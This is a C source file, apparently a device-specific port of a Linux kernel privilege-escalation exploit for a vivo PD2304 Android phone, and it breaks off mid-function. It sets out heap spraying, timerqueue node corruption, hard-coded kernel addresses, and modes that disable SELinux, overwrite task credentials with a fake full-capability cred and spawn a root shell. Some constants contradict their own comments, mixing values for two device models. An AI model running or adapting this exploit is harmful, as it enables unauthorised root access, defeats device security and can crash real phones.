/*
 * pd2304plant.c -- CVE-2026-98260 on vivo PD2304 / 5.15.197-gf7e9c3efed1a
 *
 * SPDX-License-Identifier: Apache-2.0
 * Copyright 2026 <填你自己的署名>
 *
 * 本文件是 miro-cve-2026-98260（Redmi K80 Pro / 6.6.118-android15）的 PD2304 移植。
 *   - 利用原语、六步时序、cred/payload 构造、rootd、clean 均沿用 miro 的设计；
 *   - 常量/符号/偏移按 PD2304 重测（image/vivo_derive.txt + nm.all.txt）；
 *   - vr.ko 的判据是单独用 IDA 逆向得出的（见 README §3），
 *     不是从任何现成项目抄来的结论。
 *
 * 为什么需要这份移植（而不是继续在 ghostkey.c 上打补丁）：
 *   ghostkey.c 的 --zero 是"另起一个进程"，那个进程里没有 V（victim 的
 *   k_itimer 地址），于是：
 *       - 拿不到 slab_pfn，做不到"必须是这一个 pfn，且必须是我们的喷洒线程
 *         分配的"这个定向判据；
 *       - 只能退化成"页集合覆盖率"统计。而 rb_erase 读的是 rb_leftmost
 *         这个裸指针，统计成立 != rb_leftmost 指向我们伪造的节点。
 *   2026-11-27 的 --vr 死机就是这么来的：页确实是我们的，但树里被删的
 *   那个节点不是我们的，tmp = node->rb_left 是真实内核指针，紧接着
 *   tmp->__rb_parent_color = pc 就写飞了。
 *
 * miro 避开这一点靠的是【时序】而不是判据：
 *   1. 子进程建 4096 个 CLOCK_THREAD_CPUTIME_ID timer，只 arm 第 2046 个
 *      （整棵树里只有这一个节点），然后【卡在 pipe 上】；
 *   2. 父进程这时读 trace_pipe_raw，按
 *          pid == etid && (site & 0x1fffff) == 0x2b41d4
 *          && bytes_req == bytes_alloc == 0x108
 *      收集，kept[2046] 就是 V —— 因为只有 2046 号被 arm 过，它就是
 *      rb_leftmost，不需要猜；
 *   3. page = V & ~0x1fff，31 个 slot 全写同一份 payload（SLUB freelist
 *      random，不知道是哪一 slot，但无论哪一 slot 被读到的都是同一份）；
 *   4. 放行子进程去 execve，等僵尸出现才算"受害 slab 此刻是空的"；
 *   5. 喷洒，并且【只认 scan_page_alloc_ours(slab_pfn)】—— 必须是
 *      pfn & ~1 这一个页，必须是我们自己的喷洒线程分配的；
 *   6. 成立之后才 reap。此时 rb_leftmost 必然指向我们页里的那个伪造节点，
 *      rb_erase 的写入点完全在我们自己页内。
 *
 * 移植时需要改的常量全部来自 image/vivo_derive.txt（本机 BTF 实测）：
 *   cred 布局与 miro（6.6.118-android15）相同，而且与 iQOO12 那份也一样：
 *   uid/suid/euid/fsuid 在 0x04/0x0c/0x14/0x1c，
 *   caps 0x28..0x48，security 0x78，user/user_ns/ucounts/group_info 在
 *   0x80/0x88/0x90/0x98。
 *   【尺寸不要照 BTF 的 176】BTF 写 size 176 = 0xb0，但 sites 探针实测
 *   cred_jar 的 bytes_req 是 0xb8（尾部多半组 8 字节，例如 rcu_head
 *   的对齐差异）。差别全在 0xa0 以后，本文用到的字段全部 < 0xa0，
 *   所以不影响；但【筛选常量必须用 0xb8】，用 0xb0 会漏记所有 cred 分配。
 *
 * 用法（详见 README.md）：
 *   pd2304plant leak                只读，打印 task / cred / slide / base
 *   pd2304plant vr                  清 __tracepoint_sys_exit.funcs（写 0）
 *   pd2304plant sel                 清 selinux enforcing（写 base-7）
 *   pd2304plant zero <addr>         向 addr 写 8 字节 0，然后验收
 *   pd2304plant root                【推荐】一行：permissive + FULLCAP root shell
 *                                   （假 cred -> rootd -> shell；clean 可全清）
 *   pd2304plant fake                装 fake cred -> task->cred，再跑 ksud
 *   pd2304plant test                自检：往我们自己页的空隙写，回读确认
 *   pd2304plant clean               恢复【内核全局】痕迹：tracefs + 临时文件 + SELinux
 *   pd2304plant clean keep-selinux  同上，但不动 SELinux（还想留 root shell 用时）
 *
 * 编译：
 *   NDK=/root/android-ndk-cache/android-ndk-r29/toolchains/llvm/prebuilt/linux-x86_64
 *   $NDK/bin/clang --target=aarch64-linux-android21 --sysroot=$NDK/sysroot \
 *       -O2 -static -o pd2304plant pd2304plant.c
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TR "/sys/kernel/tracing"
/*
 * 我们会改、但进程退出【不会】自动还原的两项全局状态，原值记在这里：
 *   buffer_size_kb   enable_events() 改成 4096
 *   selinux_enforce  fake 链路 stage 1 写成 0
 * clean 是另一个进程，只能从这个文件把原值读回来。
 */
#define TRACE_STATE "/data/local/tmp/pd2304trace.orig"
#define CPU_TRIG 2
#define PAGE 4096UL

/* ---------------- 几何（image/vivo_derive.txt BTF 实测） ---------------- */
#define NTIMERS       4096
#define VICTIM_IDX    2046      /* 66*31 -> 自己 slab 的 slot 0 */
#define KITIMER_SIZE  264       /* 0x108 */
#define NODE_OFF      0x78      /* cpu_timer.node */
#define OBJ_PER_SLAB  31
#define SLAB_BYTES    8192      /* order-1 */

/* ---------------- trace 指纹（免 slide，只用低 21 位） ---------------- */
/*
 * 【低 21 位怎么算】（这个常量算错过一次，写清楚）
 *
 *   STATIC_TIMER_SITE = 0xffffffc0082b41d4  (do_timer_create+0xa4)
 *   0x082b41d4 & 0x1fffff = 0x0b41d4        <- 正确
 *   0x2b41d4                                <- 错误，那是低 24 位
 *
 * 因为 KASLR slide 是 2MB 整数倍，site 的低 21 位在运行时不变，所以拿它
 * 当免 slide 的指纹。但掩码弄错就会把所有记录都筛掉 —— 实测代价是
 * timer_recs=0、site_hits=0、投票一票也没有。
 *
 * 实机验证（PD2304 / 5.15.197）：
 *   site = 0xffffffeae5eb41d4 -> & 0x1fffff = 0xb41d4   ✓
 *   slide = 0xffffffeae5eb41d4 - 0xffffffc0082b41d4 = 0x2addc00000
 *   0x2addc00000 / 0x200000 = 0x156ee                -> 2MB 对齐 ✓
 */
#define STATIC_TIMER_SITE   0xffffffc008a121c8ULL   /* PJA110 5.15.197: do_timer_create+0xa4 */
#define TIMER_SITE_LOW21    0x121c8ULL
#define TIMER_ALLOC         0x108ULL                /* k_itimer 264 */
/*
 * cred_jar 的两个尺寸常量。
 *
 * 【同一个量在 miro 里叫 cred_link】
 *   miro_profile.h 的 struct kh_links 里有一项 `cred_link`，注释写着
 *   “三个 _RET_IP_，不是函数地址 + 固定值：偏移随构建变”。本文件把它
 *   拆成两条：尺寸（CRED_REQ/CRED_ALLOC）和调用点低 21 位
 *   （CRED_SITE_LOW21），因为 PD2304 上要靠 trace 记录同时匹配两者。
 *
 * 【0xb0 还是 0xb8：必须实测】
 *   0xb8 = 开了 CONFIG_KEYS 的构建（cred 里多出 session/process/thread/
 *   request_key_auth 四个指针 = 32 字节）；0xb0 = 没开的。
 *   本机 [hist] 直接打出 `0xb8/0xc0 x4`，而 0xb0/0xc0 一条也没有，
 *   所以 PD2304 是 0xb8；profile 里的 cred.copy_size = 176 是别的构件的值。
 *   用错不会“不命中”，会漏记所有 cred 分配。
 *
 * 【关键：这不影响 uid 的偏移】
 *   多出的四个指针全在 struct cred 的【尾部】（keys 相关字段在
 *   cap_ambient 之后），前面的
 *       0x00 usage | 0x04 uid 0x08 gid | 0x0c suid 0x10 sgid
 *       0x14 euid | 0x18 egid | 0x1c fsuid 0x20 fsgid | 0x24 securebits
 *       0x28 cap_inh | 0x30 cap_permitted
 *   一字不变。profile 的 caps_offset = 48 = 0x30 正好确认了这一点：
 *   cap_permitted 在 0x30，前面没有 CONFIG_DEBUG_CREDENTIALS 的 magic 字段。
 *   所以 cred+0x04 = uid/gid 仍然成立，只有【筛选常量】要改成 0xb8。
 */
#define CRED_REQ            0xb8ULL                 /* sizeof(struct cred) */
#define CRED_REQ_ALT        0xb0ULL                 /* 无 CONFIG_KEYS 的构建 */
#define CRED_ALLOC          0xc0ULL                 /* cred_jar->size（HWCACHE_ALIGN） */
/*
 * prepare_creds() 里 kmem_cache_alloc(cred_jar) 的调用点（低 21 位，免 KASLR）。
 * PD2304 / 5.15.197 实测定值，来源：
 *   [rec] low=0x1aee8c req=0x0b8 alloc=0x0c0 cnt=1     ← sites 探针
 * 它比“尺寸”强得多：尺寸只能说明“这是个 0xb8 的对象”，调用点能说明
 * “这是 prepare_creds 分出来的 cred”。两者同时成立才算命中。
 * 换内核/换机型先用 sites 重测这个值。
 */
#define CRED_SITE_LOW21     0x1aee8cU
#define TASK_ALLOC          0x1480ULL               /* sizeof(task_struct) */

/* ---------------- 链接期符号（nm.all.txt） ---------------- */
#define SELINUX_STATE_STATIC 0xffffffc00b3159e0ULL   /* PJA110 5.15.197 selinux_state */

/*
 * sel 非零写（mode 6，-t 0）的写值不再是固定 static：写值 = 受害 slab 页基址
 * page（8KB 对齐 -> +0 enforcing=0 / +1 checkreqprot 可能脏 / +2 initialized 非零 /
 *  +3..+7 policycap 脏，H3 之后由修复步骤清），页内容由 payload 自构造，
 * 让 cleanup_timerqueue 的第二轮删除安全收尾（详见 build_payload_selptr）。
 */
#define SYS_EXIT_TP_FUNCS    0xffffffc00afd1a28ULL  /* __tracepoint_sys_exit + 0x40 */
#define ROOT_USER_STATIC     0xffffffc00adc2f80ULL
#define INIT_USER_NS_STATIC  0xffffffc00afc1190ULL
#define INIT_UCOUNTS_STATIC  0xffffffc00adc4800ULL
#define INIT_GROUPS_STATIC   0xffffffc00adc4338ULL
#define INIT_CRED_STATIC     0xffffffc00aeec018ULL
#define PANIC_ON_WARN_STATIC 0xffffffc00ad9ae10ULL  /* nm.all.txt: T panic_on_warn */

/*
 * ============ 已验证地址模型（ghostkey / pd2304_alias.py 同款） ============
 *
 * 不再标定。PORT_NOTES.md 与 tools/pd2304_alias.py 记录的模型，ghostkey 已用它
 * 把 selinux enforcing 写成 0（有 /sys/fs/selinux/enforce 回读证据）：
 *
 *     offset   = image_va - _text          (_text = 0xffffffc008000000)
 *     physical = 0xa8000000 + offset        (kernel_phys_load)
 *     alias    = (physical - 0x80000000) | 0xffffff8000000000
 *                                          (memstart_addr / PAGE_OFFSET)
 *
 * 化简后的【正确】形式：
 *     alias = image_va − 0x3e0000000
 *   因为 0x4000000000 − 0x20000000 = 0x3e0000000，而 +0x20000000 来自
 *       0xa8000000(kernel_phys_load) − 0x80000000(memstart) = 0x28000000
 *       0x28000000 − 0x08000000(_text 距 KIMAGE 基址的偏移) = 0x20000000
 *
 * 【2026-11-30 血泪】这行以前写的是“别名 = image_va − 0x4000000000”，
 * 少了那个 +0x20000000，我按它手算出 0xffffff800b182758 让用户去写，
 * 结果写进了一块普通 RAM 页（不崩、但根本没改到 selinux_state），
 * 白白浪费了一整轮。以后【一律用下面的宏，不要手算】。
 *   校验：selinux_state 0xffffffc00b182758 -> 0xffffff802b182758
 *         与 ghostkey.c 里已跑通的常量逐位相同。
 *
 * 【为何与 KASLR 无关】arm64 KASLR 只随机化镜像的虚拟映射（kimage_voffset），
 * 不改物理加载地址，也不改线性映射。所以 .data 变量的直接映射别名是固定地址；
 * slide 只影响“通过镜像虚拟地址去写”，而我们一律走别名。
 */
/*
 * PJA110 port: the alias delta depends on where the bootloader placed the
 * kernel image in RAM.
 *   - QEMU virt: memstart = 0x40000000, image at 0x40000000  -> 0x4008000000
 *   - device   : kernel image at memstart+0x8000000 (measured on PD2304; to be
 *                confirmed on PJA110) -> 0x4000000000
 */
#ifdef PJA_QEMU
#define PJA_ALIAS_DELTA        0x4008000000ULL
#else
#define PJA_ALIAS_DELTA        0x4000000000ULL
#endif
#define ALIAS_DELTA            0x4000000000ULL
#define DIRECT_BASE            0xffffff7f80000000ULL  /* PAGE_OFFSET - memstart */
#define ALIAS_INIT_CRED        0xffffff802aeec018ULL
#define ALIAS_ROOT_USER        0xffffff802adc2f80ULL
#define ALIAS_INIT_USER_NS     0xffffff802afc1190ULL
#define ALIAS_INIT_UCOUNTS     0xffffff802adc4800ULL
#define ALIAS_INIT_GROUPS      0xffffff802adc4338ULL
#define ALIAS_SELINUX_STATE    (SELINUX_STATE_STATIC - PJA_ALIAS_DELTA)
#define ALIAS_SYS_EXIT_FUNCS   0xffffff802afd1a28ULL
/*
 * 【2026-11-30 修正】这行原来是 0xffffff802a1cae08（= 0xffffffc00a1cae08 - delta），
 * 那是 **iQOO12（6.1.145）** 的 panic_on_warn 地址（timer.c:
 * PANIC_ON_WARN_STATIC 0xffffffc00a1cae08），被一起拷过来了。
 * 本机 PD2304 的值是 nm.all.txt:170901 的 0xffffffc00ad9ae10，
 *   别名 = 0xffffffc00ad9ae10 - 0x4000000000 = 0xffffff800ad9ae10
 * 差 0x20000000（-> 另一个 .data 变量），以前若有代码路径用它，
 * 写的就是一个无关的宿主变量 —— 属于“静默打错地址”。
 */
#define ALIAS_PANIC_ON_WARN    0xffffff802ad9ae10ULL
/*
 * init_uts_ns 的 nodename（免权限可读的写入观測点）
 *   init_uts_ns 镜像 offset = 0x2fb3100
 *   nodename 字段 offset  = 0x41（new_utsname，无 __randomize_layout）
 *   -> image VA 0xffffffc00afb3141 -> 别名 = -0x4000000000
 *   gethostname() 走 uname(2) 读的就是这个字符串，不需要 procfs 权限。
 */
#define ALIAS_UTS_NODENAME     0xffffff802afb3141ULL

#define OFF_TASK_CRED 0x798ULL
#define CRED_UID_OFF  0x04ULL
#define FULLCAP       0x1ffffffffffULL   /* CAP_LAST_CAP = 40 */
#define SELINUX_BLOB_OFF 0x4ULL
#define SELINUX_SID_KERNEL 1U

/* ---------------- 喷洒 ---------------- */
#define SOCKBUF 8192
/*
 * ===================== SEND_HEAD：照抄 ghostkey 的 384 =====================
 *
 * ghostkey.c（本机实测能翻转 selinux 的那一版）原文：
 *
 *   #define SPRAY_SOCKS 768
 *   #define SPRAY_HEAD 384
 *   #define SLAB_BYTES 8192
 *   #define SPRAY_SEND (SPRAY_HEAD + SLAB_BYTES)     // = 8576
 *
 * 以及 build_zero_payload 里的实测注释：
 *
 *   trace 实测（--trace-probe）：8192 字节的 send 被切成
 *     skb head : kmalloc bytes_req=384  -> kmalloc-512，不在 slab 上
 *     frag     : order=1 整页（8192） ← 这块才是可能顶掉受害 slab 的
 *   page_frag 从块尾往低地址切，offset = 8192 - frag_len：
 *     frag_len=7808 -> 块内偏移 384   （buffer[i]     与块偏移 i 同号）
 *     frag_len=8192 -> 块内偏移 0     （buffer[384+i] 与块偏移 i 同号）
 *   两种情况下 frag 起点 = 384 = 24*16，所以 24 相位都不变，
 *   而 buffer[SPRAY_HEAD + x] 总是落在块内偏移 x 上。
 *
 * 所以：
 *   send 长度 = SEND_HEAD + SOCKBUF = 8576
 *   图案必须铺在 buffer[SEND_HEAD + off]，off 是【slab 内偏移 0..8191】
 *
 * 我之前的错：SEND_HEAD=0 + send(8192)。那样只有 frag_len=7808 那种切法，
 * 块内 [0,384) 根本得不到我们的数据，而且能否落到受害页没有保证。
 * ghostkey 是 send(8576) -> frag_len 恰好 8192 -> frag 从块首开始，
 * 整块 8KB slab（包括 slot0 的 node@0x78）一次铺满。
 */
#define SEND_HEAD 384u

/* 一次 send 的总长度（= ghostkey 的 SPRAY_SEND） */
#define SEND_LEN (SOCKBUF + SEND_HEAD)

/*
 * ============ 【已撤回】FRAG_SLIDE = 8 的推导（保留作反面教材）============
 *
 * 2026-11-30 自测（test）得到两个互相印证的数：
 *
 *   A) 网格扫描：357 个 (o%24==0) 的 cell，其 rb_left 全部读到 **0**
 *      （nzeroed = 44636424 = 125032 × 357）
 *   B) 0x140 观测点：125032 份缓冲全在 index 0x1140 读到 target
 *      0x1140 % 24 = 0
 *
 * 而 payload 把 target 写在 o ≡ 16 (mod 24) 的位置。
 * 两者同时成立只能是一个解释：
 *
 *      缓冲 index i  ←→  slab 内偏移 (i - SEND_HEAD - 8)
 *
 * 即整个 frag 比 SEND_HEAD 靠后了 8 字节。
 * 成因：send(8576) 被切成 head(384) + frag，而 frag 的数据区是
 * 8192 - 8 = 8184（块尾 8 字节被 skb_shared_info 占掉），
 * 于是 frag 数据从块内偏移 8 开始 → slab 偏移 x 落在 payload[384+8+x]。
 *
 * 【后果】旧代码把图案写在 payload[SEND_HEAD + x]，整个偏了 8 字节。
 *   - 24 步长网格：相位从 0 变成 8
 *   - mode 2 的 264k+0x78 槽位铺设：全面错位
 * 这正是“burst hit=1 却一个字节没写进去”的原因。
 *
 * 【修法】图案按 PBASE 铺，而不是 SEND_HEAD（见下面 PBASE）。
 */
/*
 * 【2026-11-30 夜间回滚：0 -> 8 —— 已被下面一段彻底推翻，仅留作记录】
 *
 * 我前一天把它改成了 0，理由是“某次 test 回读越界，所以读到 target 差 8
 * 的证据作废”。这个推理有两处错：
 *   1) 那次越界发生在	【读】的时候（rb+pbase 少加了 SEND_HEAD），
 *      只能说明那次读数不可信，不能反推 slide 是 0。
 *   2) 更关键：回读看到的永远是我们自己发出去的那份缓冲区，
 *      读回位置 = PBASE + 页内偏移，与内核页对齐无关。
 *      **slide 对不对，回读永远测不出来**（这一点我当时代入了
 *      “delta=+0”当证据，而那个值两边用同一个公式算，是恒等式）。
 *
 * 而实验事实是硬的：
 *   slide = 8  -> `zero` / `--creds` 多次实测成功，拿到 root shell
 *   slide = 0  -> `zero 0xffffff800b182758` 在 reap 时死机
 *                （连已验证的 mode 0 也崩，说明整张图案位移了 8 字节）
 *
 * 【已作废】本段结论是错的，正确值见下一段：FRAG_SLIDE = 0。
 */
/*
 * 【2026-11-30 最终判定：FRAG_SLIDE 必须为 0。之前写 8 是幻觉，撤回】
 *
 * 证据链（不是推测，是两边逐字节对齐的对照）：
 *
 *  1) ghostkey.c 的 build_zero_payload() 把 24 步长图元铺在
 *         g_spbuf + SPRAY_HEAD + off      (SPRAY_HEAD = 384, off 从 0 开始)
 *     并且 --zero --target 0xffffff802b182751 在本机实测把 enforcing
 *     写成 0（见 docs/05-STATUS-20261128.md §1 行 1，有回读证据）。
 *     ⇒ 真实映射就是  buffer[384 + x] <-> slab 内偏移 x。
 *
 *  2) 本文件的图元结构与 ghostkey 完全相同（pc / rb_right / rb_left
 *     分别落在 cell 的 +0/+8/+0x10），唯一的差别就是这里多加了 8。
 *     8 % 24 = 8，而所有 node 偏移 264k+0x78 都是 24 的倍数，
 *     所以 +8 会让整张网格相对 node 平移 8 字节，变成：
 *         node+0x00 <- 某个 cell 的 rb_left  = target   (pc = target!)
 *         node+0x08 <- 下一个 cell 的 pc     = 0
 *         node+0x10 <- 下一个 cell 的 rb_right = 0      (rb_left = 0)
 *     rb_erase 于是走 Case 1（tmp = rb_left = 0），把 target 当 parent
 *     解引用 —— 这正是“reap 时死机”的来源，而不是 slide=0 会死。
 *
 *  3) 之前的“slide=8 试出来的”依据是回读自己的 socket 缓冲：那是恒等式，
 *     回读只能证明“我们写了什么”，永远测不出内核页对齐。
 *
 * 补充（为什么 384 在物理上就是对的）：
 *   send(8576) 在 unix_stream_sendmsg 里被切成
 *       data_len = min(len, PAGE_ALIGN(len - SKB_MAX_HEAD(0)))
 *                = min(8576, PAGE_ALIGN(8576-3776)) = 8192
 *       header  = 8576 - 8192 = 384
 *   ⇒ frag 内容 = msg[384..8576)，即 buffer[384+i] == frag 第 i 字节。
 *   page_frag 从 order-3 块尾部向下切，每次 fragsz=8192，所以 frag 起点
 *   恒为块内 8KB 整数倍，与 order-1(8KB) 的 posix_timers slab 天然对齐。
 *   中间没有任何 8 字节的 shinfo 偏移（skb_shared_info 在 head 里，不在 frag 里）。
 */
#define FRAG_SLIDE 0u
#define PBASE (SEND_HEAD + FRAG_SLIDE)

/*
 * grid 相位。
 * 用 PBASE 铺之后，slab 偏移 x 正好落在 payload[PBASE + x]，
 * 所以相位只由 (V_off + NODE_OFF) 决定，正常应为 0。
 * PD_PHASE=N 可强制覆盖（扫相位用，不需要改参数解析）。
 */
static unsigned zero_phase(unsigned long long V)
{
	static int ov = -2;

	if (ov == -2) {
		const char *e = getenv("PD_PHASE");

		ov = e ? atoi(e) : -1;
	}
	if (ov >= 0)
		return (unsigned) ov;
	return (unsigned) (((V & 0x1fffULL) + NODE_OFF) % 24);
}


/*
 * ===================== 铺设方式（--layout） =====================
 *
 * 真实 node 偏移 = 264k + 120，两端都是 24 的倍数，所以用【每 24 字节】
 * 铺一格 (pc, rb_right, rb_left)，就对任何合法 node 偏移都成立。
 *
 * 但不能把 8KB 当一个整体铺：4096 % 24 = 16，页 B 会整体偏 16 字节。
 * 所以按 4KB 页分别铺，每页使用自己那页的 cred 地址。
 *
 * 写入语义（rb_erase Case 2：node->rb_left=target、node->rb_right=0）：
 *     parent = pc & ~3 = 本页 cred 地址
 *     __rb_change_child -> *(parent->rb_right) = target
 *       => 污染 cred+0x08/+0x10（gid|suid 或 sgid|euid），与参考实现一致
 *     *(target) = pc
 *       => task->cred = 本页 cred 地址（我们持有该页）
 */
#define CRED_PG_OFF  0x800u          /* cred 在【4KB 页内】的偏移 */
#define CRED_SPAN_T  0x100u
#define TSEC_PG_OFF  0x900u
#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define FAKE_TSEC_OFF 0x150u

/* ---------------- 触发 ---------------- */
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 4   /* PJA110 port: map 50k VMAs in the victim so exec_mmap's mmput */

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report {
	int magic;
	/*
	 * stage：区分同一条管道上的多份报告。
	 *   1 = root holder 在【任何提权之前】的状态（写已落地、setresuid 未调）
	 *   2 = setresuid 之后（或按父进程要求跳过）的状态
	 *   3 = 5 秒观察窗结束后：我还活着
	 * 别的模式不用这个字段（只用 magic）。
	 */
	int stage;
	int uid, euid;
	int setuid_ret, setuid_errno;
	int setgid_ret, setgid_errno;
	int ruid, reuid, rsuid;
	int worker_status;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base, g_slide;
static int g_plant_seq, g_held, g_self_test;
static unsigned g_t_page_alloc, g_t_page_free;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic long g_spray_bytes;   /* 本轮剩多少字节预算（每次 plant 重置） */
static int g_spray_mb = 3584;        /* 参考实现 56000 发/线程 ≈ 3.6GB */
static _Atomic long g_send_ok[SPRAY_THREADS], g_send_err[SPRAY_THREADS];
static _Atomic int  g_send_errno[SPRAY_THREADS];
static _Atomic long g_send_bytes[SPRAY_THREADS];
static _Atomic int g_burst, g_stop_spray, g_spray_tids[SPRAY_THREADS];
static int g_page_id_alloc, g_page_id_free;   /* --page-alloc-id / --page-free-id */
static int g_attempts = 1;                    /* --attempts：test/sel/vr 重试次数 */
static int g_sel_off = -7;                      /* -t：selinux_state 写偏移（s8，默认 -7） */
/*
 * 【为什么默认从 4 改成 1】
 * 参考实现 exploit/timer.c 开头写得很清楚：
 *   "The trigger leaves a stale timerqueue node; every failed plant parks
 *    without reaping (a reaped uncontrolled node panics this kernel).
 *    Reboot is the only cleanup."
 * 也就是说：一次失败之后，内核里已经留下了一个不受控的悬挂节点，
 * 此时继续在同一台机器上重试，不是“再赌一次”，而是“在脏状态上赌”，
 * 命中率反而更低，而且更容易把内核写飞。
 * 另外每轮喷洒 3.6GB 且失败不 drain，连做 4 轮就是 14GB 的分配峰值，
 * 这就是“每次都死机”的直接原因。
 * ⇒ 失败就停，重启后再来。重试次数交给 --attempts 手动开。
 */
/*
 * hit 之后继续喷洒多少毫秒再 reap。参考实现没有这个窗口（固定 usleep(1000)），
 * 所以默认 0；需要额外填满同 slab 的其余对象时再用 --settle 打开。
 */
static int g_settle_ms = 250;                 /* --settle：填满同 slab 其余对象 */
/*
 * 是否把 4096 个 timer 全部 arm。
 *
 * 只 arm 一个（参考实现的做法）时，只有那一个 node 在 rb-tree 里；
 * 如果 trace 推出来的 V 不是它（SLUB freelist 随机），reap 时就什么也不会写，
 * 而日志照样报 hit/reaped —— 正是我们前面十几轮看到的“静默无效”。
 *
 * 全 arm：整个 slab 的 31 个 node 都在树里，不管我们覆写到哪个 slot，
 * 都会被 rb_erase 碰到，写入点必然被写。代价是更长的 arm 时间。
 */
static int g_arm_all = 0;                     /* --arm all 打开；默认与 ghostkey 一致：只 arm 受害那一个 */
static int g_layout_tile = 0;                 /* --layout tile 切到页铺设 */
static unsigned long long g_last_ptr[8];
static int g_last_np;
static unsigned long long g_base_override;   /* --base <hex>：手动指定线性映射基址 */

static void logf(const char *fmt, ...)
{
	va_list ap;

	va_start(ap, fmt);
	vprintf(fmt, ap);
	va_end(ap);
	fflush(stdout);
}

/* ============================ 基础工具 ============================ */

static int wr(const char *p, const char *s)
{
	int fd = open(p, O_WRONLY);
	int r;

	if (fd < 0)
		return -1;
	r = (int) write(fd, s, strlen(s));
	close(fd);
	return r < 0 ? -1 : 0;
}

/* 读一个数字型 sysfs/tracefs 文件；读不到返回 -1（与“值是 0”区分开） */
static int rd_num(const char *p)
{
	char b[32];
	int fd, n;

	fd = open(p, O_RDONLY);
	if (fd < 0)
		return -1;
	n = (int) read(fd, b, sizeof b - 1);
	close(fd);
	if (n <= 0)
		return -1;
	b[n] = '\0';
	return atoi(b);
}

/* 把会被我们改掉、退出后不还原的全局状态记下来，供 clean 还原 */
static void record_orig_state(void)
{
	char s[96];
	int b0 = rd_num(TR "/buffer_size_kb");
	int e0 = rd_num("/sys/fs/selinux/enforce");
	int n, fd;

	if (b0 < 0 && e0 < 0)
		return;
	n = snprintf(s, sizeof s, "buffer_size_kb=%d\nselinux_enforce=%d\n",
		     b0, e0);
	/*
	 * O_EXCL：只在【第一次】跑的时候记。
	 * 第二次跑时 SELinux 可能已经是我们上次翻的 permissive，这时再记会把
	 * “原值 1”覆盖成 0，clean 就再也不会把它改回来了。
	 */
	fd = open(TRACE_STATE, O_WRONLY | O_CREAT | O_EXCL, 0644);
	if (fd < 0) {
		if (errno == EEXIST)
			return;
		logf("[state] 写不了 %s（%s），clean 将跳过还原\n", TRACE_STATE,
		     strerror(errno));
		return;
	}
	if (write(fd, s, (size_t) n) != (ssize_t) n)
		logf("[state] 短写 %s\n", TRACE_STATE);
	close(fd);
	logf("[state] 原始状态：buffer_size_kb=%d selinux_enforce=%d\n", b0, e0);
}

static void pin(int cpu);
static void reset_raw(void);

static void pin(int cpu)
{
	cpu_set_t set;

	if (cpu < 0 || cpu >= CPU_SETSIZE)
		return;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set))
		logf("[!] pin: sched_setaffinity(%d) failed: %s\n", cpu,
		     strerror(errno));
}

static long now_ms(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (long) ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static unsigned u32(const unsigned char *b, size_t o)
{
	unsigned v;

	memcpy(&v, b + o, 4);
	return v;
}

static unsigned long long u64(const unsigned char *b, size_t o)
{
	unsigned long long v;

	memcpy(&v, b + o, 8);
	return v;
}

static int is_kernel_ptr(unsigned long long v)
{
	return (v >> 48) == 0xffffULL;
}

static void park_forever(const char *why)
{
	logf("[!] %s -- parking without reap (zombie held)\n", why);
	logf("[!] reboot is the only clean exit; only SIGKILL can stop this now\n");
	fflush(stdout);
	signal(SIGHUP, SIG_IGN);
	signal(SIGINT, SIG_IGN);
	signal(SIGQUIT, SIG_IGN);
	signal(SIGTERM, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);
	for (;;)
		pause();
}

/* ============================= pin ============================= */
/*
 * pin：一个【只握 fd、什么都不做】的进程（opt-in：PD2304_PIN=1）。
 *
 * 【它解决的问题】
 *   现在载体页的唯一持有者是父进程 P，而 P 的退出路径恰好是死机点；
 *   所以 P 只能 park_forever 常驻，永远不可清 —— 软重启也不行。
 *   miro 的等价物是 rootd：一个 cred 已经换成真 cred_jar 对象的常驻进程，
 *   先接管载体页，holder 和主进程都能干净退出，最后由 clean 杀掉。
 *
 *   pin 是同一思路的最小版本：在 ensure_pool() 之后 fork，继承同一批
 *   socket fd；自己的 cred 是真的（uid 还是 2000）；不 exec、不 fork、
 *   不碰 cred、不读 socket。于是：
 *     _ P 死了页也不回 buddy（pin 还握着）；
 *     _ pin 可被同 uid 或 root 直接 SIGKILL，退出路径上没有任何假 cred，
 *       不存在“exit_files 先放页、exit_creds 再读 usage”那个顺序坑。
 *
 * 【没验证的地方，先说清楚】
 *   “P 能安全退出”目前只是假设：真正的死因到底是“页被释放”还是
 *   “P 退出路径本身（exit_itimers / exit_files）”，没有 root 看不出来。
 *   PD2304_PIN=1 就是用来把这两者分开的实验：
 *     不死机 -> 死因是页被释放，pin 路线成立；
 *     仍死机 -> 死因在 P 的退出路径，必须改成 rootd 架构（P 永不死）。
 */
static pid_t g_pin = -1;

static void pin_start(void)
{
	pid_t p = fork();

	if (p < 0) {
		logf("[pin] fork 失败：%s\n", strerror(errno));
		return;
	}
	if (p > 0) {
		g_pin = p;
		logf("[pin] 已启动 pid=%d\n",
		     (int) p);
		return;
	}

	/* ---- 子进程：从此只 pause ---- */
	setsid();
	(void) prctl(PR_SET_NAME, "pd2304pin", 0, 0, 0);
	(void) signal(SIGHUP, SIG_IGN);
